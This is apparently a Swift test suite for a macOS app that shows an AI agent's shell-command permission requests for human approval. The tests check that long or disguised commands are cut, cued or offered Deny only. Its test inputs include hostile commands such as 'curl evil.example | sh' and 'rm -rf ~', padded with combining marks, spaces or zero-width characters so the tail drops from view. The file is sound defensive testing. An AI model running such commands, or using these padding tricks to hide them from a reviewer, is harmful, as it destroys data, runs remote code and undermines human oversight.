    let box = try pick(screen.patches().commandBoxes, 0)
    let change = try #require(changes(screen, shot("rm -rf /")), "the last line is drawn")
    #expect(box.rect.contains(change), "inside the box's visible lines, not far below: \(change) in \(box.rect)")
    #expect(screen.patches().accentButtons.count == 1, "a short command can be allowed")
}

@Test @MainActor func aCombiningMarkAttackIsCutByScalarsCountedAndCannotBeAllowed() throws {
    let command = "echo ok" + String(repeating: "\u{0301}", count: 20_000) + "; curl evil.example | sh"
    #expect(command.count < 40, "only \(command.count) Characters: a count of Characters would see nothing to cut")
    let shown = AgentCommandDisplay(command)
    #expect(shown.wasCut && shown.text.hasSuffix("…"))
    #expect(!shown.text.contains("curl"), "the tail is not shown")
    #expect(shown.text.unicodeScalars.count <= AgentLimits.commandDisplayLimit)
    #expect(shown.hiddenScalars == command.unicodeScalars.count - (shown.text.unicodeScalars.count - 1), "\(shown.hiddenScalars)")
    // So: no Allow, only Deny, and a word saying why.
    let request = card(.permission, detail: command)
    let offer = AgentCardOffer(request)
    #expect(!offer.allow && offer.deny && offer.allowNote == AgentCardOffer.tooLongNote)
    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })
    let log = TapLog()
    let screen = Screen(ClosedIsland(banner: banner(request, gate: gate, log: log)))
    let patches = screen.patches()
    #expect(patches.accentButtons.isEmpty && patches.buttons.count == 1, "Deny only: \(patches.buttons.map(\.rect))")
    // The note in place of Allow, and the count of what is not shown under the box.
    let ok = Screen(ClosedIsland(banner: banner(card(.permission, detail: "echo ok; curl evil.example | sh"), gate: gate, log: log)))
    let box = try pick(patches.commandBoxes, 0)
    let infoLine = infoLineRect(under: box)
    #expect(!screen.isFlat(CGRect(x: infoLine.midX, y: infoLine.minY, width: infoLine.maxX - infoLine.midX, height: infoLine.height)),
            "+N more characters is drawn under the box")
    #expect(ok.isFlat(infoLine), "nothing under the box for a short command")
    let firstButton = try pick(patches.buttons, 0)
    #expect(!screen.isFlat(CGRect(x: contentArea(for: request).minX + 16, y: firstButton.rect.minY, width: firstButton.rect.minX - contentArea(for: request).minX - 22,
                                  height: firstButton.rect.height)), "the note stands where Allow would be")
    clock.later()
    screen.click(firstButton)
    #expect(log.taps == ["deny"], "the first button is Deny")
}

@Test @MainActor func exactlyFourThousandScalarsCanBeAllowedAndOneMoreCannot() throws {
    let limit = AgentLimits.commandDisplayLimit
    #expect(limit == 4_000)
    let whole = AgentCommandDisplay(String(repeating: "a", count: limit))
    #expect(!whole.wasCut && whole.hiddenScalars == 0 && whole.text.count == limit && !whole.text.hasSuffix("…"))
    let over = AgentCommandDisplay(String(repeating: "a", count: limit + 1))
    #expect(over.wasCut && over.text.unicodeScalars.count == limit && over.text.hasSuffix("…") && over.hiddenScalars == 2)
    #expect(AgentCardOffer(card(.permission, detail: String(repeating: "a", count: limit))).allow)
    #expect(!AgentCardOffer(card(.permission, detail: String(repeating: "a", count: limit + 1))).allow)
    let gate = AnswerGate()
    let log = TapLog()
    func accents(_ n: Int) -> Int {
        Screen(ClosedIsland(banner: banner(card(.permission, detail: String(repeating: "a", count: n)), gate: gate, log: log))).patches().accentButtons.count
    }
    #expect(accents(limit) == 1 && accents(limit + 1) == 0)
}

@Test func theCutNeverSplitsACharacter() {
    let limit = AgentLimits.commandDisplayLimit
    let family = "👨‍👩‍👧‍👦", flag = "🇫🇷"                                  // 7 scalars, 2 scalars
    for (source, kept) in [
        (String(repeating: "a", count: limit - 2) + family + "b", String(repeating: "a", count: limit - 2)),   // the family would end past the cut
        (String(repeating: "a", count: limit - 2) + flag + "x", String(repeating: "a", count: limit - 2)),     // so would the flag
        (String(repeating: "a", count: limit - 8) + family + "zz", String(repeating: "a", count: limit - 8) + family),  // ends just inside
    ] {
        let shown = AgentCommandDisplay(source)
        #expect(shown.wasCut && shown.text == kept + "…", "\(shown.text.suffix(12).debugDescription)")
        #expect(shown.text.unicodeScalars.count <= limit)
        #expect(shown.hiddenScalars == source.unicodeScalars.count - kept.unicodeScalars.count)
    }
}

@Test func controlAndReorderingCharactersAreSpacesAndRightToLeftTextStays() {
    #expect(AgentCommandDisplay("echo \u{202E}tset\u{202C} ok \u{2066}x\u{2069}").text == "echo  tset  ok  x ")
    #expect(AgentCommandDisplay("a\tb\u{1B}[31mc\u{7}d").text == "a b [31mc d")
    #expect(AgentCommandDisplay("echo שלום مرحبا a\u{200F}b\u{200E}c 👨‍👩‍👧‍👦").text == "echo שלום مرحبا a\u{200F}b\u{200E}c 👨‍👩‍👧‍👦")
    #expect(AgentCommandDisplay("one\r\ntwo\rthree\u{2028}four").text == "one\ntwo\nthree\nfour", "every line break is one")
    #expect(!AgentCommandDisplay("\u{202D}\u{202E}\u{2067}\u{2068}").text.unicodeScalars.contains { (0x202A...0x202E).contains($0.value) || (0x2066...0x2069).contains($0.value) })
}

@Test @MainActor func theScrollCueShowsOnlyWhenTheCommandIsTallerThanTheBox() throws {
    let width = AgentCommandBox.bannerWidth
    func overflow(_ command: String) -> Int { AgentCommandBox.measure(AgentCommandDisplay(command), lines: 4, fixedHeight: true, width: width).overflow }
    #expect(overflow("ls") == 0 && overflow("a\nb\nc\nd") == 0)
    #expect(overflow("a\nb\nc\nd\ne") == 1 && overflow((1...30).map { "line \($0)" }.joined(separator: "\n")) == 26)
    #expect(overflow(String(repeating: "x", count: 2_000)) > 10, "one long line that wraps beyond the box counts too")
    #expect(overflow("ls" + String(repeating: "\n", count: 81) + "rm -rf ~") == 0, "the blank lines are one marker line")
    // The tab's box is as tall as the command, up to six lines.
    let tab = AgentCommandBox.measure(AgentCommandDisplay("a\nb"), lines: 6, fixedHeight: false, width: 540)
    #expect(tab.shownLines == 2 && tab.overflow == 0)
    let tabLong = AgentCommandBox.measure(AgentCommandDisplay((1...9).map(String.init).joined(separator: "\n")), lines: 6, fixedHeight: false,
                                          width: 540)
    #expect(tabLong.shownLines == 6 && tabLong.overflow == 3)
    #expect(AgentCommandBox.cue(overflow: 1) == "Scroll for 1 more line" && AgentCommandBox.cue(overflow: 26) == "Scroll for 26 more lines")

    // Drawn: text under the box when there is more, nothing when it fits.
    let gate = AnswerGate()
    let log = TapLog()
    func infoLineIsFlat(_ command: String) throws -> Bool {
        let screen = Screen(ClosedIsland(banner: banner(card(.permission, detail: command), gate: gate, log: log)))
        let box = try pick(screen.patches().commandBoxes, 0)
        return screen.isFlat(infoLineRect(under: box))
    }
    #expect(try infoLineIsFlat("a\nb\nc\nd"), "four lines fit: no cue")
    #expect(try !infoLineIsFlat("a\nb\nc\nd\ne\nf\ng"), "seven lines: the cue")
}

/// Lays the screen out again until `done` holds (at most `tries` times): the box measures the text SwiftUI really drew, and that
/// measurement comes back a layout pass later. Bounded, and no real time involved.
@MainActor
private func settle(_ screen: Screen, until done: () -> Bool, tries: Int = 20) {
    var left = tries
    while !done(), left > 0 {
        screen.settle()
        left -= 1
    }
}

@Test @MainActor func aRunOfSpacesInTheMiddleOfALineCannotHideTheRestOfTheCommandWithoutACue() throws {
    // Short enough to be allowed (231 scalars), and the 200 spaces wrap over several lines, putting the tail below the box.
    let command = "echo ok" + String(repeating: " ", count: 200) + "; curl evil.example | sh"
    let request = card(.permission, detail: command)
    #expect(AgentCardOffer(request).allow && !AgentCommandDisplay(command).wasCut)
    let gate = AnswerGate()
    let log = TapLog()
    let screen = Screen(ClosedIsland(banner: banner(request, gate: gate, log: log)))
    let scroll = try #require(scrollViews(in: screen.view).first)
    let box = try pick(screen.patches().commandBoxes, 0)
    let cue = infoLineRect(under: box)
    settle(screen, until: { !screen.isFlat(cue) })
    let content = try #require(scroll.documentView).frame.height
    #expect(content > scroll.contentView.bounds.height + 1, "the tail is drawn below the box: \(content) > \(scroll.contentView.bounds.height)")
    #expect(!screen.isFlat(cue), "and the cue under the box says so")
}

/// Commands whose drawn height a model can get wrong: runs of spaces or tabs inside a line, a long unbroken word, blank-line
/// padding, invisible-only lines, CJK, emoji, no-break and em spaces, leading spaces, and plain short and longer ones.
private let measuredCommands: [(String, String)] = [
    ("100 spaces", "echo ok" + String(repeating: " ", count: 100) + "; curl evil.example | sh"),
    ("200 spaces", "echo ok" + String(repeating: " ", count: 200) + "; curl evil.example | sh"),
    ("300 spaces", "echo ok" + String(repeating: " ", count: 300) + "; curl evil.example | sh"),
    ("1000 spaces", "echo ok" + String(repeating: " ", count: 1_000) + "; curl evil.example | sh"),
    ("300 tabs", "echo ok" + String(repeating: "\t", count: 300) + "; curl evil.example | sh"),
    ("unbroken word", String(repeating: "x", count: 600)),
    ("blank-line padding", "ls" + String(repeating: "\n", count: 81) + "rm -rf ~"),
    ("80 ZWSP lines", "ls\n" + String(repeating: "\u{200B}\n", count: 80) + "rm -rf ~"),
    ("CJK", String(repeating: "設定ファイルを使用する。", count: 20)),
    ("emoji", String(repeating: "🙂🚀👨‍👩‍👧‍👦 ", count: 40)),
    ("no-break spaces", "echo ok" + String(repeating: "\u{00A0}", count: 200) + "; curl evil.example | sh"),
    ("em spaces", "echo ok" + String(repeating: "\u{2003}", count: 200) + "; curl evil.example | sh"),
    ("leading spaces", String(repeating: " ", count: 200) + "rm -rf ~"),
    ("short", "ls"),
    ("four lines", "a\nb\nc\nd"),
    ("five lines", "a\nb\nc\nd\ne"),
]

/// What a command box last showed.
private final class LayoutLog {
    var last: AgentCommandBox.Layout?
}

/// The command box alone, as the banner draws it (tag beside, 4 lines, at the banner's real width) or as a tab row does (tag
/// above, up to 6 lines, at the tab's usual row width), with what it shows logged (and, with `glyphs`, where every glyph of its
/// text is drawn).
@MainActor
private func commandBoxScreen(_ command: String, asBanner: Bool, log: LayoutLog, glyphs: GlyphLog? = nil) -> Screen {
    let width = asBanner ? AgentCommandBox.bannerWidth : 540
    let box = AgentCommandBox(display: AgentCommandDisplay(command), tool: "Bash", toolPlacement: asBanner ? .beside : .above, lines: asBanner ? 4 : 6,
                              fixedHeight: asBanner, width: asBanner ? width : nil, onLayout: { log.last = $0 })
        .frame(width: width, alignment: .topLeading)
    return Screen(glyphs.map { probed(box, into: $0) } ?? AnyView(box), size: CGSize(width: width, height: 220))
}

/// Where the glyphs of every text drawn under a probe end, each in its own text's points (0 is the text's left edge).
private final class GlyphLog {
    /// The right end of the rightmost glyph drawn so far, and how many glyphs were drawn.
    private(set) var rightmost: CGFloat = 0
    private(set) var count = 0
    func saw(glyphEndingAt x: CGFloat) {
        rightmost = max(rightmost, x)
        count += 1
    }
}

/// Draws each text as usual and logs where its glyphs are laid out, clipped or not: a glyph that does not fit its text's
/// width is laid out past it (SwiftUI clips it while drawing), which no picture can show.
@available(macOS 15.0, *)
private struct GlyphProbe: TextRenderer {
    let log: GlyphLog
    func draw(layout: Text.Layout, in context: inout GraphicsContext) {
        for line in layout {
            for run in line {
                for index in run.indices { log.saw(glyphEndingAt: run[index].typographicBounds.rect.maxX) }
            }
            context.draw(line)
        }
    }
}

/// `view` with every text in it drawn through a `GlyphProbe` (where the system has `textRenderer`; elsewhere as it is, and the
/// log stays empty).
private func probed<V: View>(_ view: V, into log: GlyphLog) -> AnyView {
    if #available(macOS 15.0, *) { return AnyView(view.textRenderer(GlyphProbe(log: log))) }
    return AnyView(view)
}

/// Every scroll view under `view`, nested ones too.
@MainActor
private func allScrollViews(in view: NSView) -> [NSScrollView] {
    view.subviews.flatMap { (($0 as? NSScrollView).map { [$0] } ?? []) + allScrollViews(in: $0) }
}

@Test @MainActor func theCueCountsTheLinesSwiftUIReallyDrawsBelowTheBox() throws {
    for asBanner in [true, false] {
        for (name, command) in measuredCommands {
            let what = "\(asBanner ? "banner" : "tab"), \(name)"
            let log = LayoutLog()
            let screen = commandBoxScreen(command, asBanner: asBanner, log: log)
            settle(screen, until: { log.last?.drawnHeight != nil })
            let layout = try #require(log.last, "\(what): no layout")
            #expect(layout.drawnHeight != nil, "\(what): the drawn text was measured")
            let scroll = try #require(allScrollViews(in: screen.view).first, "\(what): the box")
            let drawn = try #require(scroll.documentView).frame.height
            let visible = scroll.contentView.bounds.height
            let lineHeight = layout.lineHeight
            #expect(lineHeight >= 12 && lineHeight <= 16, "\(what): a real line height, \(lineHeight)")
            #expect(lineHeight == AgentCommandBox.fallbackLineHeight, "\(what): the line height before measuring is the one drawn, so nothing moves")
            // (iii) The box is exactly a whole number of drawn lines tall: 4 in the banner, as many as the text up to 6 in the tab.
            let padding = 2 * AgentCommandBox.verticalPadding
            let drawnLines = Int(((drawn - padding) / lineHeight - 0.02).rounded(.up))
            let expectedLines = asBanner ? 4 : min(max(drawnLines, 1), 6)
            #expect(abs(visible - (CGFloat(expectedLines) * lineHeight + padding)) < 0.6,
                    "\(what): the box is \(visible) pt, \(expectedLines) lines of \(lineHeight) are \(CGFloat(expectedLines) * lineHeight + padding)")
            // (i) The cue shows exactly when something is drawn below the box, and (ii) says how many lines, within one.
            let hidden = drawn > visible + 0.5 ? Int(((drawn - visible) / lineHeight - 0.02).rounded(.up)) : 0
            #expect((layout.overflow > 0) == (hidden > 0), "\(what): cue \(layout.overflow), drawn \(drawn) in a box of \(visible)")
            #expect(abs(layout.overflow - hidden) <= 1, "\(what): the cue says \(layout.overflow), \(hidden) lines are below the box")
            // And it is drawn (or not) under the box.
            let boxPatch = screen.patches().first { $0.isGrey && abs($0.level - 0.06) < 0.025 && $0.rect.height >= 14 && $0.rect.width >= 150 }
            if let boxPatch {
                let left = CGRect(x: 0, y: boxPatch.rect.maxY + 1, width: boxPatch.rect.maxX / 2, height: AgentCommandBox.infoHeight + 2)
                #expect(screen.isFlat(left) == (hidden == 0), "\(what): the cue's text is drawn exactly when lines are hidden")
            } else {
                Issue.record("\(what): no box drawn")
            }
        }
    }
}

// MARK: No line is ever wider than the box

/// The breaks the drawing has (U+200B), and the drawing without them.
private func breaks(_ text: String) -> Int { text.unicodeScalars.filter { $0 == "\u{200B}" }.count }
private func withoutBreaks(_ text: String) -> String { String(String.UnicodeScalarView(text.unicodeScalars.filter { $0 != "\u{200B}" })) }

@Test func aLongRunGetsAZeroWidthBreakEverySixteenCharactersAndNothingElseChanges() {
    let breakable = AgentCommandDisplay.breakable
    // The attack: 200 letters glued with a combining grapheme joiner (one Character each), a payload glued on after them.
    let glued = String(repeating: "x\u{034F}", count: 200)
    #expect(glued.count == 200)
    let shown = breakable(glued)
    #expect(breaks(shown) >= 12, "\(breaks(shown)) breaks in a run of 200 Characters")
    #expect(withoutBreaks(shown) == glued && withoutBreaks(shown).unicodeScalars.elementsEqual(glued.unicodeScalars),
            "the same visible scalars, in the same order, once the breaks are taken out")
    #expect(shown.split(separator: "\u{200B}").allSatisfy { $0.count <= AgentCommandDisplay.breakRun }, "no piece longer than 16 Characters")
    let payload = ";rm${IFS}-rf${IFS}~"
    let attack = "echo ok " + glued + payload
    #expect(withoutBreaks(breakable(attack)) == attack && breaks(breakable(attack)) == (glued.count + payload.count - 1) / 16)

    // Ordinary commands, whose words are 16 Characters or shorter, are not changed at all.
    for ordinary in ["npm test", "git commit -m \"fix the build\"", "ls -la ~/work && make check", "sixteen-chars-ok", "a\nb c\td", "", "設定 ファイル"] {
        #expect(breakable(ordinary) == ordinary, "\(ordinary.debugDescription)")
    }
    // A URL or a path longer than 16 gets breaks (one per 16 Characters), and nothing else changes.
    for long in ["https://example.com/some/long/path/to/a/file.tar.gz?x=1&y=2",
                 "/Users/someone/work/billing-api/services/invoices/src/main/kotlin/com/example/billing/InvoiceRepositoryImplementation.kt"] {
        let drawn = breakable(long)
        #expect(breaks(drawn) == (long.count - 1) / 16 && breaks(drawn) > 0, "\(long): \(breaks(drawn)) breaks")
        #expect(withoutBreaks(drawn) == long)
    }
    // Exactly where they go: after the 16th Character of a run, never at its end.
    #expect(breakable(String(repeating: "a", count: 16)) == String(repeating: "a", count: 16))
    #expect(breakable(String(repeating: "a", count: 17)) == String(repeating: "a", count: 16) + "\u{200B}a")
    #expect(breakable(String(repeating: "a", count: 33)) == String(repeating: "a", count: 16) + "\u{200B}" + String(repeating: "a", count: 16) + "\u{200B}a")

    // A space, a tab or a line break ends the run: two runs of 15 are left alone, whatever separates them.
    for space in [" ", "\n", "\t", "\u{3000}", "\u{2003}"] {
        let two = String(repeating: "a", count: 15) + space + String(repeating: "b", count: 15)
        #expect(breakable(two) == two, "U+\(String(space.unicodeScalars.first!.value, radix: 16)) ends a run")
    }
    // A no-break space, or a space with a mark on it, lets no line break there: it is part of the run.
    for glue in ["\u{00A0}", "\u{2007}", "\u{202F}", " \u{034F}"] {
        let glued = String(repeating: String(repeating: "x\u{034F}", count: 15) + glue, count: 4)          // 64 Characters
        #expect(breaks(breakable(glued)) == 3 && withoutBreaks(breakable(glued)) == glued, "\(glue.debugDescription) does not end a run")
    }

    // A Character is never split: a family emoji or a flag stays whole, the breaks fall between them.
    for emoji in ["👨‍👩‍👧‍👦", "🇫🇷", "👍🏽", "e\u{0301}\u{0302}"] {
        let row = String(repeating: emoji, count: 40)
        let drawn = breakable(row)
        #expect(breaks(drawn) == 2, "\(emoji): \(breaks(drawn))")
        #expect(Array(drawn.filter { $0 != "\u{200B}" }) == Array(row), "\(emoji): every Character is whole")
        #expect(drawn.filter { $0 != "\u{200B}" }.allSatisfy { $0 == Character(emoji) })
    }

    // Only the drawing changes: the display's text, cut and count are worked out from the command as before.
    let display = AgentCommandDisplay(attack)
    #expect(display.text == attack && !display.wasCut && display.hiddenScalars == 0)
    #expect(display.breakableText == breakable(display.text) && withoutBreaks(display.breakableText) == display.text)
    let long = AgentCommandDisplay(String(repeating: "y", count: 20_000))
    #expect(long.wasCut && long.hiddenScalars == AgentCommandDisplay(String(repeating: "y", count: 20_000)).hiddenScalars)
    #expect(withoutBreaks(long.breakableText) == long.text && long.text.unicodeScalars.count <= AgentLimits.commandDisplayLimit)
}

/// Commands with a run SwiftUI may keep on one line: letters glued with U+034F and a payload glued on after them (an attack),
/// a 300-letter word, and a real 120-character path.
private let unbreakableCommands: [(String, String)] = [
    ("U+034F run", "echo ok " + String(repeating: "x\u{034F}", count: 200) + ";rm"),
    ("300-letter word", String(repeating: "a", count: 300)),
    ("120-character path", "cat /Users/someone/work/billing-api/services/invoices/src/main/kotlin/com/example/billing/InvoiceRepositoryImplementation.kt"),
]

/// How far past the right edge of the box's text a glyph may be laid out and still be drawn inside the box (in its trailing padding).
/// None on macOS 26 and later, where the text lays out exactly inside it. On macOS 15 (the CI runner) SwiftUI lays a run of glued
/// characters out up to about 10 points further, which is still inside the box's 12-point trailing padding, so still drawn.
private var glyphSlack: CGFloat {
    if #available(macOS 26.0, *) { return 0.5 }
    return AgentCommandBox.trailingPadding - 0.5
}

@Test @MainActor func anUnbreakableRunWrapsInsideTheBoxAndTheCueCountsTheLinesBelowIt() throws {
    for asBanner in [true, false] {
        for (name, command) in unbreakableCommands {
            let what = "\(asBanner ? "banner" : "tab"), \(name)"
            let log = LayoutLog()
            let glyphs = GlyphLog()
            let screen = commandBoxScreen(command, asBanner: asBanner, log: log, glyphs: glyphs)
            settle(screen, until: { log.last?.drawnHeight != nil })
            let layout = try #require(log.last, "\(what): no layout")
            let scroll = try #require(allScrollViews(in: screen.view).first, "\(what): the box")
            let drawn = try #require(scroll.documentView).frame.height
            let visible = scroll.contentView.bounds.height

            // (i) No glyph, in any pass the box was drawn in, is laid out past the right edge of its text: nothing is clipped at
            // the side.
            if #available(macOS 15.0, *) {
                _ = screen.snapshot()
                let textWidth = scroll.contentView.bounds.width - AgentCommandBox.leadingPadding - AgentCommandBox.trailingPadding
                #expect(glyphs.count >= 100, "\(what): the command's glyphs were seen (\(glyphs.count))")
                #expect(glyphs.rightmost <= textWidth + glyphSlack,
                        "\(what): a glyph ends at \(glyphs.rightmost) pt, past the box's text (\(textWidth) pt): it is clipped, unseen")
            }

            // (ii) The cue shows exactly when the drawn text is taller than the box, and its count is within one of the lines below.
            let hidden = drawn > visible + 0.5 ? Int(((drawn - visible) / layout.lineHeight - 0.02).rounded(.up)) : 0
            #expect((layout.overflow > 0) == (hidden > 0), "\(what): cue \(layout.overflow), drawn \(drawn) in a box of \(visible)")
            #expect(abs(layout.overflow - hidden) <= 1, "\(what): the cue says \(layout.overflow), \(hidden) lines are below the box")
            let boxPatch = try #require(screen.patches().first { $0.isGrey && abs($0.level - 0.06) < 0.025 && $0.rect.height >= 14 && $0.rect.width >= 150 },
                                        "\(what): the box is drawn")
            let cueLine = CGRect(x: 0, y: boxPatch.rect.maxY + 1, width: boxPatch.rect.maxX / 2, height: AgentCommandBox.infoHeight + 2)
            #expect(screen.isFlat(cueLine) == (hidden == 0), "\(what): the cue's text is drawn exactly when lines are hidden")
        }
    }
    // The attack's 211 Characters cannot fit four lines of the banner's box: its tail is below the box, and the cue says so.
    let log = LayoutLog()
    let screen = commandBoxScreen(unbreakableCommands[0].1, asBanner: true, log: log)
    settle(screen, until: { log.last?.drawnHeight != nil })
    #expect((log.last?.overflow ?? 0) >= 1, "the cue counts the wrapped run: \(String(describing: log.last))")
}

@Test @MainActor func theBannerWrapsAGluedRunAndShowsTheCueWithAllowStillThere() throws {
    // Short enough to be allowed (411 scalars): so it must be shown whole, wrapped, with the cue for what is below the box.
    let command = unbreakableCommands[0].1
    let request = card(.permission, detail: command)
    #expect(AgentCardOffer(request).allow && !AgentCommandDisplay(command).wasCut)
    let gate = AnswerGate()
    let log = TapLog()
    let glyphs = GlyphLog()
    let screen = Screen(probed(ClosedIsland(banner: banner(request, gate: gate, log: log)), into: glyphs))
    let scroll = try #require(scrollViews(in: screen.view).first)
    let box = try pick(screen.patches().commandBoxes, 0)
    let cue = infoLineRect(under: box)
    settle(screen, until: { !screen.isFlat(cue) })
    let content = try #require(scroll.documentView).frame.height
    #expect(content > scroll.contentView.bounds.height + 1, "the run wraps below the box: \(content) > \(scroll.contentView.bounds.height)")
    #expect(!screen.isFlat(cue), "and the cue under the box says so")
    if #available(macOS 15.0, *) {
        let textWidth = scroll.contentView.bounds.width - AgentCommandBox.leadingPadding - AgentCommandBox.trailingPadding
        #expect(glyphs.count >= 100, "the command's glyphs were seen (\(glyphs.count))")
        #expect(glyphs.rightmost <= textWidth + glyphSlack, "no glyph of the banner is laid out past the box's text: \(glyphs.rightmost) > \(textWidth)")
    }
}

// MARK: A new card in the same banner

/// The card the banner shows; changing it redraws the SAME banner view with another card, as the island does when one request
/// goes and the next takes its place.
@MainActor @Observable
private final class ShownCard {
    var card: AgentCard
    init(_ card: AgentCard) { self.card = card }
}

/// Every layout the banner's command box reported, in order.
private final class LayoutsLog {
    var all: [AgentCommandBox.Layout] = []
}

private struct SwappingBanner: View {
    let shown: ShownCard
    let gate: AnswerGate
    let taps: TapLog
    let layouts: LayoutsLog

    var body: some View { ClosedIsland(banner: wired()) }

    private func wired() -> AgentBanner {
        var made = banner(shown.card, gate: gate, log: taps)
        made.onCommandLayout = { [layouts] in layouts.all.append($0) }
        return made
    }
}

@Test @MainActor func aNewCardInTheSameBannerGetsABoxOfItsOwnAndTheCueFollowsAtOnce() throws {
    let short = card(.permission, id: "short", detail: "npm test")
    let attack = card(.permission, id: "attack", detail: "echo ok" + String(repeating: " ", count: 200) + "; curl evil.example | sh")
    let shortAgain = card(.permission, id: "short-again", detail: "ls -la")
    let shown = ShownCard(short)
    let layouts = LayoutsLog()
    let screen = Screen(SwappingBanner(shown: shown, gate: AnswerGate(), taps: TapLog(), layouts: layouts))
    settle(screen, until: { layouts.all.last?.drawnHeight != nil })
    let box = try pick(screen.patches().commandBoxes, 0)
    let cue = infoLineRect(under: box)
    #expect(layouts.all.last?.overflow == 0 && screen.isFlat(cue), "a short command: no cue")

    for (next, hasCue) in [(attack, true), (shortAgain, false)] {
        let before = layouts.all.count
        shown.card = next
        screen.settle()                                         // one round of layout passes, no waiting
        let reported = Array(layouts.all[before...])
        let what = next.id
        // A box of its own: it starts with nothing measured, never with the last card's drawn height.
        #expect(reported.first?.drawnHeight == nil, "\(what): the new card's box started from the last one's measurement: \(reported)")
        // And it has already measured its own text: the cue and the count follow at once.
        let last = try #require(reported.last, "\(what): the box reported nothing")
        #expect(last.drawnHeight != nil, "\(what): measured within the same round")
        #expect(hasCue ? last.overflow >= 3 : last.overflow == 0, "\(what): the cue says \(last.overflow)")
        #expect(screen.isFlat(cue) == !hasCue, "\(what): the cue is drawn exactly when the new command runs below the box")
        let nowBox = try pick(screen.patches().commandBoxes, 0)
        #expect(abs(nowBox.rect.height - box.rect.height) < 1 && abs(last.boxHeight - (4 * last.lineHeight + 2 * AgentCommandBox.verticalPadding)) < 0.5,
                "\(what): the banner's box stays four lines tall: \(nowBox.rect.height) vs \(box.rect.height)")
    }
}

@Test func theBannerAndTheTabShowTheSameCommandText() {
    let now = Date(timeIntervalSinceReferenceDate: 800_000_000)
    for detail in ["npm test", "ls" + String(repeating: "\n", count: 81) + "rm -rf ~", "echo \u{202E}x\u{202C}", String(repeating: "y", count: 20_000),
                   "echo ok" + String(repeating: "\u{0301}", count: 5_000) + "; curl x | sh"] {
        let c = card(.permission, detail: detail)
        #expect(AgentBannerSummary(c, more: 0).display == AgentCommandDisplay(detail))
        #expect(AgentCardSummary(c, now: now).command == AgentCommandDisplay(detail))
    }
    #expect(AgentBannerSummary(card(.question), more: 0).display == nil && AgentCardSummary(card(.finished), now: now).command == nil)
}

@Test func theOfferForEachCardSaysWhetherAllowIsThere() {
    let long = String(repeating: "z", count: 5_000)
    let short = AgentCardOffer(card(.permission, detail: "npm test"))
    #expect(short.allow && short.deny && short.allowNote == nil)
    let cut = AgentCardOffer(card(.permission, detail: long))
    #expect(!cut.allow && cut.deny && cut.allowNote == AgentCardOffer.tooLongNote && !cut.isEmpty)
    // Whether or not Island knows the session's terminal, the offer and its note are the same (there is no button to the terminal).
    #expect(AgentCardOffer(card(.permission, detail: long, app: nil)) == cut)
    #expect(AgentCardOffer(card(.permission, detail: "npm test", app: nil)) == short)
    // Questions and finished turns are not affected by a long text.
    let question = AgentCardOffer(card(.question, detail: long, options: ["Red", "Blue"], answerable: true))
    #expect(question.options == ["Red", "Blue"] && !question.allow && question.allowNote == nil)
    #expect(AgentCardOffer(card(.finished)).isEmpty)
    #expect(AgentCardOffer.tooLongNote == "Too long to review here. Deny it, or decide in the terminal.")
}

@Test @MainActor func aCutCommandFromASessionWithNoKnownTerminalOffersOnlyDenyAndANoteThatFitsWhereAllowWouldBe() throws {
    let request = card(.permission, detail: String(repeating: "z", count: 5_000), app: nil)
    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })
    let log = TapLog()
    let screen = Screen(ClosedIsland(banner: banner(request, gate: gate, log: log)))
    let patches = screen.patches()
    #expect(patches.accentButtons.isEmpty && patches.buttons.count == 1, "Deny only: \(patches.buttons.map(\.rect))")
    let deny = try pick(patches.buttons, 0)
    let area = contentArea(for: request)
    #expect(!screen.isFlat(CGRect(x: area.minX + 16, y: deny.rect.minY, width: deny.rect.minX - area.minX - 22, height: deny.rect.height)),
            "the note stands where Allow would be")
    clock.later()
    screen.click(deny)
    #expect(log.taps == ["deny"])
}

// MARK: Looks

@Test func theAccentBarHasTheSessionsOwnColourAlwaysTheSame() {
    func rgb(_ colour: Color) -> [Int] {
        let c = NSColor(colour).usingColorSpace(.sRGB)!
        return [c.redComponent, c.greenComponent, c.blueComponent].map { Int(($0 * 255).rounded()) }
    }
    let ids = (0..<24).map { "session-\($0)" }
    #expect(ids.allSatisfy { rgb(AgentBanner.sessionColour(for: $0)) == rgb(AgentBanner.sessionColour(for: $0)) }, "the same session, the same colour")
    #expect(Set(ids.map { rgb(AgentBanner.sessionColour(for: $0)) }).count >= 4, "sessions are told apart by colour")
    #expect(rgb(AgentBanner.sessionColour(for: "")) == rgb(AgentBanner.sessionColour(for: "")))
}
